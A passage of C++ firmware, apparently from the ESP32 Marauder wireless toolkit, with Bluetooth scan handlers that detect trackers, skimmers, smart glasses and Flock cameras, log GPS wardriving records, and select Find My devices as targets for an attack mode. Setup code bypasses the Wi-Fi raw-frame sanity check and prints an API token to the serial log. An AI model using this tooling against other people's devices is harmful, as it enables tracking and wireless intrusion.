                      display_string.concat(" ");
                      display_string.concat(screenName(advertisedDevice->getName().c_str()));
                      uint8_t temp_len = display_string.length();
                      for (uint8_t i = 0; i < 40 - temp_len; i++)
                      {
                        display_string.concat(" ");
                      }
                      if (!display_obj.printing) {
                        display_obj.loading = true;
                        display_obj.queueLine(display_string);
                        display_obj.loading = false;
                      }
                    }
                  #endif
                }
              }
              else
              {
                Serial.print(advertisedDevice->getAddress().toString().c_str());
              }
              Serial.println(advertisedDevice->getRSSI());
            }
          }
          else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_DETECT_FOLLOW) {
            int frame_check = wifi_scan_obj.update_mac_entry(mac_char, advertisedDevice->getRSSI(), true);
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_RAYBAN) { // Filters from https://github.com/NullPxl
            bool match = false;

            // Check manufacturer ID
            if ((advertisedDevice->haveManufacturerData()) && (!match)) {
              std::string m_data = advertisedDevice->getManufacturerData();
              if (m_data.length() >= 2) {
                uint16_t companyId = ((uint8_t)m_data[1] << 8) | (uint8_t)m_data[0];

                if (wifi_scan_obj.isBlockedIdentifier(companyId)) {
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }

                if (wifi_scan_obj.isMetaIdentifier(companyId))
                  match = true;
              }
            }

            // Check Service UUID
            if ((advertisedDevice->haveServiceUUID()) && (!match)) {
              for(int i = 0; i < advertisedDevice->getServiceUUIDCount(); i++) {
                BLEUUID serviceUUID = advertisedDevice->getServiceUUID(i);
                String uuidStr = String(serviceUUID.toString().c_str());
                uuidStr.toLowerCase();
                
                uint16_t identifier = extract16BitFromUUID(uuidStr);

                if (identifier != 0) {
                  if (wifi_scan_obj.isBlockedIdentifier(identifier)) {
                    wifi_scan_obj.bt_cb_busy = false;
                    return;
                  }

                  if (wifi_scan_obj.isMetaIdentifier(identifier))
                    match = true;
                }
              }
            }

            // Check Service Data
            if ((advertisedDevice->haveServiceData()) && (!match)) {
              BLEUUID svcDataUUID = advertisedDevice->getServiceDataUUID();
              String uuidStr = String(svcDataUUID.toString().c_str());
              uuidStr.toLowerCase();
              
              uint16_t identifier = extract16BitFromUUID(uuidStr);
              if(identifier != 0) {
                if (wifi_scan_obj.isBlockedIdentifier(identifier)) {
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }

                if (wifi_scan_obj.isMetaIdentifier(identifier))
                  match = true;
              }
            }

            // Check for old MAC
            if (match) {

              if (!wifi_scan_obj.seen_mac(mac_char)) {
                wifi_scan_obj.save_mac(mac_char);

                display_string = "Meta Device: ";
                display_string.concat((String)advertisedDevice->getRSSI());
                display_string.concat(F(" "));
                Serial.print(F("Meta Device: "));
                Serial.print(advertisedDevice->getRSSI());
                Serial.print(F(" "));
                if(advertisedDevice->getName().length() != 0)
                {
                  display_string.concat(screenName(advertisedDevice->getName().c_str()));
                  Serial.println(advertisedDevice->getName().c_str());
                }
                else
                {
                  display_string.concat(screenMac(advertisedDevice->getAddress().toString().c_str()));
                  Serial.println(advertisedDevice->getAddress().toString().c_str());
                }

                #ifdef HAS_SCREEN
                  uint8_t temp_len = display_string.length();
                  for (uint8_t i = 0; i < 40 - temp_len; i++)
                  {
                    display_string.concat(" ");
                  }
                    
                  display_obj.queueLine(display_string);
                #endif
              }
            }
          }
          wifi_scan_obj.bt_cb_busy = false;
          return;
        }
    };
  #else
    class bluetoothScanAllCallback: public NimBLEScanCallbacks {
    
        void onResult(const NimBLEAdvertisedDevice* advertisedDevice) override {

          extern WiFiScan wifi_scan_obj;

          String name = advertisedDevice->getName().c_str();
          int name_length = advertisedDevice->getName().length();
          int rssi = advertisedDevice->getRSSI();
          String mac = advertisedDevice->getAddress().toString().c_str();
          unsigned char mac_char[6];
          wifi_scan_obj.copyNimbleMac(advertisedDevice->getAddress(), mac_char);

          if (wifi_scan_obj.currentScanMode == BT_SCAN_FOX_HUNT)
            wifi_scan_obj.updateBluetoothFoxHuntRssi(mac_char, mac, rssi);
          #ifdef HAS_NIMBLE_2
            const std::vector<unsigned char>& payLoad = advertisedDevice->getPayload();
            size_t len = payLoad.size();
          #endif

          if (wifi_scan_obj.bt_pending_clear)
            return;

          wifi_scan_obj.bt_cb_busy = true;
    
          int buf = 0;
            
          String display_string = "";

          if ((wifi_scan_obj.currentScanMode == REMOTE_ID_SCAN_ALL) ||
              (wifi_scan_obj.currentScanMode == REMOTE_ID_SCAN_TARGET)) {
            wifi_scan_obj.processRemoteIdBlePayload(payLoad.data(), len, mac_char, rssi,
                advertisedDevice->isLegacyAdvertisement()
                    ? RemoteIdTransport::BleLegacy
                    : RemoteIdTransport::BleExtended);
            wifi_scan_obj.bt_cb_busy = false;
            return;
          }

          if (wifi_scan_obj.currentScanMode == BT_ATTACK_FINDMY_LIVE) {
            if (connectionPending) {
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }

            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
              if (!payLoad) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }
            #else
              const std::vector<unsigned char>& payLoad = advertisedDevice->getPayload();
              size_t len = payLoad.size();
            #endif

            bool match = false;
            if (len >= 4) {
              for (size_t i = 0; i <= len - 4; i++) {
                if (payLoad[i] == 0x1E && payLoad[i+1] == 0xFF && payLoad[i+2] == 0x4C && payLoad[i+3] == 0x00) {
                  match = true;
                  break;
                }
                if (payLoad[i] == 0x4C && payLoad[i+1] == 0x00 && payLoad[i+2] == 0x12) {
                  match = true;
                  break;
                }
              }
            } else {
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }

            bool is_fmna = false;
            bool is_dult = false;

            if (advertisedDevice->isAdvertisingService(FMNA_SERVICE_UUID)) {
              is_fmna = true;
            }
            else if (advertisedDevice->isAdvertisingService(DULT_SERVICE_UUID)) {
              is_dult = true;
            }

            if ((match) || (is_fmna) || (is_dult)) {
              pendingAddress = advertisedDevice->getAddress();
              Serial.println("Detected " + String(pendingAddress.toString().c_str()));
              connectionPending = true;
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }
          }

          else if ((wifi_scan_obj.currentScanMode == BT_SCAN_AIRTAG) ||
              (wifi_scan_obj.currentScanMode == BT_SCAN_AIRTAG_MON)) { 
            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
              if (!payLoad) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }
            #endif

            bool match = false;
            if (len >= 4) {
              for (size_t i = 0; i <= len - 4; i++) {
                if (payLoad[i] == 0x1E && payLoad[i+1] == 0xFF && payLoad[i+2] == 0x4C && payLoad[i+3] == 0x00) {
                  match = true;
                  break;
                }
                if (payLoad[i] == 0x4C && payLoad[i+1] == 0x00 && payLoad[i+2] == 0x12) {
                  match = true;
                  break;
                }
              }
            } else {
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }

            bool is_fmna = false;
            bool is_dult = false;

            if (advertisedDevice->isAdvertisingService(FMNA_SERVICE_UUID)) {
              is_fmna = true;
            }
            else if (advertisedDevice->isAdvertisingService(DULT_SERVICE_UUID)) {
              is_dult = true;
            }

            if ((match) || (is_fmna) || (is_dult)) {
              mac.toUpperCase();

              for (int i = 0; i < airtags->size(); i++) {
                // Airtag is in list already. Update RSSI
                if (mac == airtags->get(i).mac) {
                  AirTag old_airtag = airtags->get(i);
                  old_airtag.rssi = rssi;
                  old_airtag.last_seen = millis();
                  airtags->set(i, old_airtag);
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }
              }

              Serial.print((String)rssi + " " + mac);

              AirTag airtag;
              airtag.mac = mac;
              #ifndef HAS_NIMBLE_2
                airtag.payload.assign(payLoad, payLoad + len);
                airtag.payloadSize = len;
              #else
                airtag.payload = payLoad;
                airtag.payloadSize = payLoad.size();
              #endif              
              airtag.rssi = rssi;
              airtag.last_seen = millis();
              if (is_fmna)
                airtag.is_fmna = true;
              else if (is_dult)
                airtag.is_dult = true;
              else
                airtag.is_airtag = true;
              airtag.device_address = advertisedDevice->getAddress();

              marauder::memoryGuardedAdd(airtags, airtag);


              if (wifi_scan_obj.currentScanMode != BT_SCAN_AIRTAG_MON) {
                #ifdef HAS_SCREEN
                  display_string.concat((String)rssi);
                  display_string.concat(F(" MAC: "));
                  display_string.concat(screenMac(mac));
                  uint8_t temp_len = display_string.length();
                  for (uint8_t i = 0; i < 40 - temp_len; i++)
                  {
                    display_string.concat(" ");
                  }
                  display_obj.queueLine(display_string);
                #endif
              }
            }
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_FLIPPER) {
            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
            #endif

            bool match = false;
            String color = "";
            for (int i = 0; i <= len - 4; i++) {
              if (payLoad[i] == 0x81 && payLoad[i+1] == 0x30) {
                match = true;
                color = "Black";
                break;
              }
              if (payLoad[i] == 0x82 && payLoad[i+1] == 0x30) {
                match = true;
                color = "White";
                break;
              }
              if (payLoad[i] == 0x83 && payLoad[i+1] == 0x30) {
                color = "Transparent";
                match = true;
                break;
              }
            }

            if (match) {
              mac.toUpperCase();

              for (int i = 0; i < flippers->size(); i++) {
                if (mac == flippers->get(i).mac) {
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }
              }

              Serial.println((String)rssi + " " + mac + "\nName: " + name);

              Flipper flipper;
              flipper.mac = mac;
              flipper.name = name;
              flipper.rssi = rssi;
              flipper.last_seen = millis();

              marauder::memoryGuardedAdd(flippers, flipper);

              #ifdef HAS_SCREEN
                display_obj.queueLine("Flipper: " + screenName(name) + ",                 ");
                display_obj.queueLine("       MAC: " + screenMac(String(mac)) + ",             ");
                display_obj.queueLine("      RSSI: " + String(rssi) + ",               ");
                display_obj.queueLine("     Color: " + String(color) + "                ");
              #endif
            }
          }
          else if ((wifi_scan_obj.currentScanMode == BT_SCAN_ALL) ||
                   (wifi_scan_obj.currentScanMode == BT_SCAN_IBEACON) ||
                   (wifi_scan_obj.currentScanMode == BT_SCAN_FOX_HUNT)) {
            if (buf >= 0)
            {
              BleDevice ble_device;
              const bool is_ibeacon = marauder::parseIBeacon(payLoad.data(), len, ble_device.ibeacon);
              if (wifi_scan_obj.currentScanMode == BT_SCAN_IBEACON && !is_ibeacon) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }
              ble_device.is_ibeacon = is_ibeacon;
              ble_device.device_type = is_ibeacon ? "iBeacon" : wifi_scan_obj.classifyBLEDevice(advertisedDevice);
              if (is_ibeacon)
                ble_device.name = "iBeacon " + String(ble_device.ibeacon.major) + ":" + String(ble_device.ibeacon.minor);
              else if (name_length > 0)
                ble_device.name = name;
              else
                ble_device.name = mac;

              ble_device.rssi = rssi;
              ble_device.last_seen_ms = millis();

              memcpy(ble_device.mac, mac_char, sizeof(mac_char));
              wifi_scan_obj.retainBLEFoxHuntSubtype(advertisedDevice, ble_device);

              int device_match_check = wifi_scan_obj.seenBLEDevice(ble_device);

              if (device_match_check >= 0) {
                recon_obj.queueRepeat(ble_device.is_ibeacon ? 'I' : 'B', ble_device.mac, ble_device.rssi, 0);
                ble_device.selected = ble_devices->get(device_match_check).selected;
                ble_device.blerp_level = ble_devices->get(device_match_check).blerp_level;
                ble_device.name = ble_devices->get(device_match_check).name;
                memcpy(ble_device.mac, ble_devices->get(device_match_check).mac, sizeof(mac_char));
                ble_devices->set(device_match_check, ble_device);
                //Serial.println(ble_devices->get(device_match_check).name + " RSSI updated: " + String(ble_devices->get(device_match_check).rssi));
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              if (wifi_scan_obj.currentScanMode == BT_SCAN_FOX_HUNT) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              if (!wifi_scan_obj.retainBLEDevice(ble_device)) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              if (is_ibeacon && !wifi_scan_obj.shouldRenderIBeaconEvent(ble_device.last_seen_ms)) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              #ifndef HAS_MINI_SCREEN
                display_string.concat(text_table4[0]);
              #endif
              display_string.concat((String)rssi);
              Serial.print(rssi);
      
              display_string.concat(" ");
              Serial.print(F(" "));
              
              Serial.print(F("Device: "));
              if(name_length != 0)
              {
                display_string.concat(screenName(name));
                Serial.print(name);
                
              }
              else
              {
                display_string.concat(screenMac(mac));
                Serial.print(mac);
              }
      
              #ifdef HAS_SCREEN
                uint8_t temp_len = display_string.length();
                for (uint8_t i = 0; i < 40 - temp_len; i++)
                {
                  display_string.concat(" ");
                }
        
                Serial.println();
        
                if (!recon_obj.suppressScanUi() && !display_obj.printing) {
                  display_obj.loading = true;
                  display_obj.queueLine(display_string);
                  display_obj.loading = false;
                }
              #endif

              /*Serial.println("\n========== BLE Advertisement ==========");

              Serial.printf("Address:       %s\n", advertisedDevice->getAddress().toString().c_str());
              Serial.printf("Address Type:  %u\n", advertisedDevice->getAddressType());
              Serial.printf("RSSI:          %d dBm\n", advertisedDevice->getRSSI());
              Serial.printf("Adv Type:      %u\n", advertisedDevice->getAdvType());
              Serial.printf("Adv Length:    %u\n", advertisedDevice->getAdvLength());

              Serial.printf("Connectable:   %s\n", advertisedDevice->isConnectable() ? "yes" : "no");
              Serial.printf("Scannable:     %s\n", advertisedDevice->isScannable() ? "yes" : "no");
              Serial.printf("Legacy Adv:    %s\n", advertisedDevice->isLegacyAdvertisement() ? "yes" : "no");

              if (advertisedDevice->haveName()) {
                Serial.printf("Name:          %s\n", advertisedDevice->getName().c_str());
              }

              if (advertisedDevice->haveTXPower()) {
                Serial.printf("TX Power:      %d dBm\n", advertisedDevice->getTXPower());
              }

              if (advertisedDevice->haveAppearance()) {
                Serial.printf("Appearance:    0x%04X\n", advertisedDevice->getAppearance());
              }

              if (advertisedDevice->haveAdvInterval()) {
                Serial.printf("Adv Interval:  %u units\n", advertisedDevice->getAdvInterval());
              }

              if (advertisedDevice->haveURI()) {
                Serial.printf("URI:           %s\n", advertisedDevice->getURI().c_str());
              }

              uint8_t svcCount = advertisedDevice->getServiceUUIDCount();
              Serial.printf("Service UUIDs: %u\n", svcCount);
              for (uint8_t i = 0; i < svcCount; i++) {
                Serial.printf("  [%u] %s\n", i, advertisedDevice->getServiceUUID(i).toString().c_str());
              }

              uint8_t svcDataCount = advertisedDevice->getServiceDataCount();
              Serial.printf("Service Data:  %u\n", svcDataCount);
              for (uint8_t i = 0; i < svcDataCount; i++) {
                Serial.printf("  UUID [%u]: %s\n", i, advertisedDevice->getServiceDataUUID(i).toString().c_str());
                printStringData("  Data", advertisedDevice->getServiceData(i));
              }

              uint8_t mfgCount = advertisedDevice->getManufacturerDataCount();
              Serial.printf("Mfg Data Sets: %u\n", mfgCount);
              for (uint8_t i = 0; i < mfgCount; i++) {
                printStringData("  Mfg", advertisedDevice->getManufacturerData(i));
              }

              const std::vector<uint8_t> &payload = advertisedDevice->getPayload();
              Serial.printf("Raw Payload [%u]: ", (unsigned)payload.size());
              printHex(payload.data(), payload.size());
              Serial.println();

              Serial.println("=======================================");*/
            }
          }
          else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_WAR_DRIVE) {
            #ifdef HAS_GPS
              if (gps_obj.getGpsModuleStatus()) {
                bool do_save = false;
                if (buf >= 0)
                {                

                  if (wifi_scan_obj.seen_mac(mac_char)) {
                    wifi_scan_obj.bt_cb_busy = false;
                    return;
                  }

                  if(name_length != 0)
                  {
                    Serial.print(name);
                    
                  }
                  else
                  {
                    Serial.print(mac);
                  }

                  if (gps_obj.getFixStatus())
                    do_save = true;

                  String wardrive_line = (String)mac + ",,[BLE]," + gps_obj.getDatetime() + ",0,0," + (String)rssi + "," + gps_obj.getLat() + "," + gps_obj.getLon() + "," + gps_obj.getAlt() + "," + gps_obj.getAccuracy() + ",,0,BLE\n";
                  Serial.print(wardrive_line);

                  if (do_save && !wifi_scan_obj.isGeofencePaused())
                    buffer_obj.append(wardrive_line);
                    
                  wifi_scan_obj.save_mac(mac_char);

                  #ifndef HAS_NIMBLE_2
                    uint8_t* payLoad = advertisedDevice->getPayload();
                    size_t len = advertisedDevice->getPayloadLength();
                  #else
                    const std::vector<unsigned char>& payloadVec = advertisedDevice->getPayload();
                    const uint8_t* payLoad = payloadVec.data();
                    size_t len = payloadVec.size();
                  #endif

                  String serial;

                  // Final decision on marking as Flock Penguin battery
                  if ((wifi_scan_obj.isFlockCamera(payLoad, len, name, &serial)) || (wifi_scan_obj.checkFlockOUI(mac_char))) {
                    wifi_scan_obj.flock_devices++;
                  }

                  wifi_scan_obj.bt_frames++;
                }
              }
            #endif
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_ANALYZER) {
            wifi_scan_obj._analyzer_value++;

            if (wifi_scan_obj.analyzer_frames_recvd < 254)
              wifi_scan_obj.analyzer_frames_recvd++;

            if (wifi_scan_obj.analyzer_frames_recvd > ANALYZER_NAME_REFRESH) {
              display_string.concat((String)rssi);
              display_string.concat(" ");

              if(name_length != 0)
                display_string.concat(screenName(name));
              else
                display_string.concat(screenMac(mac));

              wifi_scan_obj.analyzer_frames_recvd = 0;
              wifi_scan_obj.analyzer_name_string = display_string;
              wifi_scan_obj.analyzer_name_update = true;
            }
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_FLOCK) {
            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
            #else
              const std::vector<unsigned char>& payloadVec = advertisedDevice->getPayload();
              const uint8_t* payLoad = payloadVec.data();
              size_t len = payloadVec.size();
            #endif

            String serial;

            // Final decision on marking as Flock Penguin battery
            if ((wifi_scan_obj.isFlockCamera(payLoad, len, name, &serial)) || (wifi_scan_obj.checkFlockOUI(mac_char))) {
              mac.toUpperCase();

              Serial.print((String)rssi + " " + mac + "\n Name: " + name + "\n Serial: ");
              Serial.println(serial.length() ? serial : "N/A");

              #ifdef HAS_SCREEN
                String display_string = "";
                display_string.concat(CYAN_KEY);
                display_string.concat(String(rssi));
                display_string.concat(" ");
                if (serial.length()) {
                  display_string.concat(serial);
                  display_string.concat(" ");
                }

                if (name.length() == 0) {
                  display_string.concat(" MAC:");
                  display_string.concat(screenMac(mac));
                }
                else {
                  display_string.concat(" ");
                  display_string.concat(screenName(name));
                }

                uint8_t temp_len = display_string.length();
                for (uint8_t i = 0; i < 40 - temp_len; i++) {
                  display_string.concat(" ");
                }

                if (!display_obj.printing) {
                  display_obj.loading = true;
                  display_obj.queueLine(display_string);
                  display_obj.loading = false;
                }
              #endif

              // To-do:
              // track in a list like AirTag / Flipper, if you want
              // (struct FlockBattery { String mac; String name; String serial; int rssi; uint32_t last_seen; }; etc.)
            }
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_SKIMMERS) {
            String bad_list[bad_list_length] = {"HC-03", "HC-05", "HC-06"};
    
            #ifdef HAS_SCREEN
              int buf = display_obj.display_buffer->size();
            #else
              int buf = 0;
            #endif
              
            if (buf >= 0)
            {
              String display_string = "";
              if(name_length != 0)
              {
                Serial.print(name);
                for(uint8_t i = 0; i < bad_list_length; i++)
                {
                  #ifdef HAS_SCREEN
                    if(strcmp(advertisedDevice->getName().c_str(), bad_list[i].c_str()) == 0)
                    {
                      display_string.concat(text_table4[1]);
                      display_string.concat(" ");
                      display_string.concat(screenName(name));
                      uint8_t temp_len = display_string.length();
                      for (uint8_t i = 0; i < 40 - temp_len; i++)
                      {
                        display_string.concat(" ");
                      }
                      if (!display_obj.printing) {
                        display_obj.loading = true;
                        display_obj.queueLine(display_string);
                        display_obj.loading = false;
                      }
                    }
                  #endif
                }
              }
              else
              {
                Serial.print(mac);
              }
              Serial.println(rssi);
            }
          }
          else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_DETECT_FOLLOW) {

            int frame_check = wifi_scan_obj.update_mac_entry(mac_char, rssi, true);
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_RAYBAN) { // Filters from https://github.com/NullPxl
            bool match = false;

            // Check manufacturer ID
            if ((advertisedDevice->haveManufacturerData()) && (!match)) {
              std::string m_data = advertisedDevice->getManufacturerData();
              if (m_data.length() >= 2) {
                uint16_t companyId = ((uint8_t)m_data[1] << 8) | (uint8_t)m_data[0];

                if (wifi_scan_obj.isBlockedIdentifier(companyId)) {
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }

                if (wifi_scan_obj.isMetaIdentifier(companyId))
                  match = true;
              }
            }

            // Check Service UUID
            if ((advertisedDevice->haveServiceUUID()) && (!match)) {
              for(int i = 0; i < advertisedDevice->getServiceUUIDCount(); i++) {
                BLEUUID serviceUUID = advertisedDevice->getServiceUUID(i);
                String uuidStr = String(serviceUUID.toString().c_str());
                uuidStr.toLowerCase();
                
                uint16_t identifier = extract16BitFromUUID(uuidStr);

                if (identifier != 0) {
                  if (wifi_scan_obj.isBlockedIdentifier(identifier)) {
                    wifi_scan_obj.bt_cb_busy = false;
                    return;
                  }

                  if (wifi_scan_obj.isMetaIdentifier(identifier))
                    match = true;
                }
              }
            }

            // Check Service Data
            if ((advertisedDevice->haveServiceData()) && (!match)) {
              BLEUUID svcDataUUID = advertisedDevice->getServiceDataUUID();
              String uuidStr = String(svcDataUUID.toString().c_str());
              uuidStr.toLowerCase();
              
              uint16_t identifier = extract16BitFromUUID(uuidStr);
              if(identifier != 0) {
                if (wifi_scan_obj.isBlockedIdentifier(identifier)) {
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }

                if (wifi_scan_obj.isMetaIdentifier(identifier))
                  match = true;
              }
            }

            // Check for old MAC
            if (match) {

              if (!wifi_scan_obj.seen_mac(mac_char)) {
                wifi_scan_obj.save_mac(mac_char);

                display_string = "Meta Device: ";
                display_string.concat((String)rssi);
                display_string.concat(F(" "));
                Serial.print(display_string);
                Serial.print(F(" "));
                if(name_length != 0)
                {
                  display_string.concat(screenName(name));
                  Serial.println(name);
                }
                else
                {
                  display_string.concat(screenMac(mac));
                  Serial.println(mac);
                }

                #ifdef HAS_SCREEN
                  uint8_t temp_len = display_string.length();
                  for (uint8_t i = 0; i < 40 - temp_len; i++)
                  {
                    display_string.concat(" ");
                  }
                    
                  display_obj.queueLine(display_string);
                #endif
              }
            }
          }

          wifi_scan_obj.bt_cb_busy = false;

          return;
        }
    };
  #endif
  static bluetoothScanAllCallback bluetoothScanCallbacks;
#endif

int WiFiScan::seenBLEDevice(BleDevice ble_device) {
  for (int i = 0; i < ble_devices->size(); i++) {
    if (ble_device.is_ibeacon) {
      if (ble_devices->get(i).is_ibeacon &&
          marauder::sameIBeacon(ble_devices->get(i).ibeacon, ble_device.ibeacon)) {
        return i;
      }
      continue;
    }
    //Serial.println("Comparing names " + ble_devices->get(i).name + " | " + ble_device.name);
    if ((ble_devices->get(i).name == ble_device.name) || (ble_device.name == "")) {
      //Serial.print("Comparing MACs ");
      //Serial.print(macToString(ble_devices->get(i).mac));
      //Serial.print(" | ");
      //Serial.println(macToString(ble_device.mac));
      //for (int x = 0; x < 6; x++) {
      //  if (ble_devices->get(i).mac[x] != ble_device.mac[x])
      //    return -1;
      //}
      return i;
    }
  }
  return -1;
}

bool WiFiScan::retainBLEDevice(const BleDevice& ble_device) {
  if (!ble_devices) return false;
  if (ble_devices->size() < MAX_RETAINED_BLE_DEVICES) {
    return marauder::memoryGuardedAdd(ble_devices, ble_device);
  }

  // Keep memory and lookup time bounded under randomized-advertisement floods.
  // Selected fox-hunt targets are never evicted.
  int oldest_index = -1;
  uint32_t oldest_seen = UINT32_MAX;
  for (int index = 0; index < ble_devices->size(); index++) {
    const BleDevice& retained = ble_devices->get(index);
    if (!retained.selected && retained.last_seen_ms <= oldest_seen) {
      oldest_seen = retained.last_seen_ms;
      oldest_index = index;
    }
  }
  if (oldest_index < 0) return false;
  ble_devices->set(oldest_index, ble_device);
  return true;
}

bool WiFiScan::shouldRenderIBeaconEvent(uint32_t current_time) {
  if (current_time - last_ibeacon_ui_update < IBEACON_UI_INTERVAL_MS) return false;
  last_ibeacon_ui_update = current_time;
  return true;
}

static uint8_t flockServiceMask(uint16_t id) {
  switch (id) {
    case 0x180A: return 0x01;
    case 0x3100: return 0x02;
    case 0x3200: return 0x04;
    case 0x3300: return 0x08;
    case 0x3400: return 0x10;
    case 0x3500: return 0x20;
    case 0x1809: return 0x40;
    case 0x1819: return 0x80;
    default:
      return 0;
  }
}

bool WiFiScan::isFlockCamera(const uint8_t* payload, size_t len, const String& name, String* serial_out) {
  bool matched = false;
  bool hasXuntongMfg = false;
  size_t mfgIndex = 0;
  uint8_t service_mask = 0;
  String advertised_name = name;
  static const uint8_t bluetooth_base[12] = {
    0xFB, 0x34, 0x9B, 0x5F, 0x80, 0x00,
    0x00, 0x80, 0x00, 0x10, 0x00, 0x00
  };

  if (payload != nullptr) {
    for (size_t offset = 0; offset < len;) {
      const size_t field_len = payload[offset];
      if (field_len == 0 || field_len > len - offset - 1) break;
      const uint8_t type = payload[offset + 1];
      const uint8_t* data = payload + offset + 2;
      const size_t data_len = field_len - 1;

      if ((type == 0x08 || type == 0x09) && advertised_name.isEmpty() && data_len != 0) {
        for (size_t i = 0; i < data_len && i < 31; i++)
          advertised_name += (char)data[i];
      } else if (type == 0xFF && data_len >= 2) {
        const uint16_t company = (uint16_t)data[0] | ((uint16_t)data[1] << 8);
        if (company == 0x09C8) {
          hasXuntongMfg = true;
          mfgIndex = offset + 1;
          matched = true;
        } else if (company == 0x034D) {
          matched = true;
        }
      } else if (type == 0x02 || type == 0x03) {
        for (size_t i = 0; i + 1 < data_len; i += 2) {
          const uint16_t id = (uint16_t)data[i] | ((uint16_t)data[i + 1] << 8);
          service_mask |= flockServiceMask(id);
        }
      } else if (type == 0x06 || type == 0x07) {
        for (size_t i = 0; i + 15 < data_len; i += 16) {
          if (memcmp(data + i, bluetooth_base, sizeof(bluetooth_base)) == 0 &&
              data[i + 14] == 0 && data[i + 15] == 0) {
            const uint16_t id = (uint16_t)data[i + 12] | ((uint16_t)data[i + 13] << 8);
            service_mask |= flockServiceMask(id);
          }
        }
      }
      offset += field_len + 1;
    }
  }

  advertised_name.toLowerCase();
  if (advertised_name.indexOf("fs ext battery") >= 0 ||
      advertised_name.indexOf("penguin") >= 0 ||
      advertised_name.indexOf("pigvision") >= 0 ||
      advertised_name.indexOf("flock") >= 0 ||
      advertised_name.indexOf("bodyworn remote") >= 0)
    matched = true;
  if ((service_mask & 0xFE) != 0) matched = true;

  // --- Serial extraction ---
  if (serial_out != nullptr) {
    *serial_out = "";

    if (hasXuntongMfg && mfgIndex > 0) {
      uint8_t adLen = payload[mfgIndex - 1];
      size_t adStart = mfgIndex - 1;
      size_t adEnd = adStart + adLen + 1;

      if (adEnd > len) {
        adEnd = len;
      }

      size_t vendorStart = mfgIndex + 3;

      if (vendorStart < adEnd) {
        bool started = false;

        for (size_t k = vendorStart; k < adEnd; k++) {
          char c = (char)payload[k];

          if (!started) {
            if (c == 'T' &&
                (k + 1) < adEnd &&
                (char)payload[k + 1] == 'N') {
              started = true;
              *serial_out += 'T';
              *serial_out += 'N';
              k++;
            }
          } else {
            if (c >= '0' && c <= '9') {
              *serial_out += c;
            } else if (c == ' ' || c == '#' || c == '-') {
              continue;
            } else {
              break;
            }
          }
        }
      }
    }
  }

  return matched;
}

void WiFiScan::RunSetup() {
  if (ieee80211_raw_frame_sanity_check(31337, 0, 0) == 1)
    this->wsl_bypass_enabled = true;
  else
    this->wsl_bypass_enabled = false;

  #ifdef HAS_PSRAM
    void* ssid_storage = ps_malloc(sizeof(LinkedList<ssid>));
    ssids = ssid_storage
        ? new (ssid_storage) LinkedList<ssid>()
        : new LinkedList<ssid>();
  #else
    ssids = new LinkedList<ssid>();
  #endif
  access_points = new LinkedList<AccessPoint>();
  stations = new LinkedList<Station>();
  airtags = new LinkedList<AirTag>();
  flippers = new LinkedList<Flipper>();
  ble_devices = new LinkedList<BleDevice>();
  ipList = new LinkedList<IPAddress>();
  probe_req_ssids = new LinkedList<ProbeReqSsid>;
  // for Pinescan
  pinescan_trackers = new LinkedList<PineScanTracker>();
  confirmed_pinescan = new LinkedList<ConfirmedPineScan>();
  pinescan_list_full_reported = false;
  // for MultiSSID
  multissid_trackers = new LinkedList<MultiSSIDTracker>();
  confirmed_multissid = new LinkedList<ConfirmedMultiSSID>();
  multissid_list_full_reported = false;

  settings_obj.loadSetting<bool>("ChanHop");

  File api_settings_file;

  #ifdef HAS_SD
    if (sd_obj.supported) {
      if (SD.exists("/wigle_api_name.txt")) {
        String contents = "";
        api_settings_file = sd_obj.getFile("/wigle_api_name.txt");
        while (api_settings_file.available()) {
          contents+=(char)api_settings_file.read();
        }

        while (contents.length() > 0) {
          char c = contents[contents.length() - 1];
          if (c == '\n' || c == '\r')
            contents.remove(contents.length() - 1);
          else
            break;
        }

        if (settings_obj.saveSetting<bool>("wu", contents)) {
          sd_obj.removeFile("/wigle_api_name.txt");
          Serial.println("Saved WiGLE API Name: " + contents);
        } else {
          Serial.println("Failed to save WiGLE API Name");
        }
        api_settings_file.close();
      }

      if (SD.exists("/wigle_api_token.txt")) {
        String contents = "";
        api_settings_file = sd_obj.getFile("/wigle_api_token.txt");
        while (api_settings_file.available()) {
          contents+=(char)api_settings_file.read();
        }

        while (contents.length() > 0) {
          char c = contents[contents.length() - 1];
          if (c == '\n' || c == '\r')
            contents.remove(contents.length() - 1);
          else
            break;
        }

        if (settings_obj.saveSetting<bool>("wt", contents)) {
          sd_obj.removeFile("/wigle_api_token.txt");
          Serial.println("Saved WiGLE API Token: " + contents);
        } else {
          Serial.println("Failed to save WiGLE API Token");
        }

        api_settings_file.close();
      }

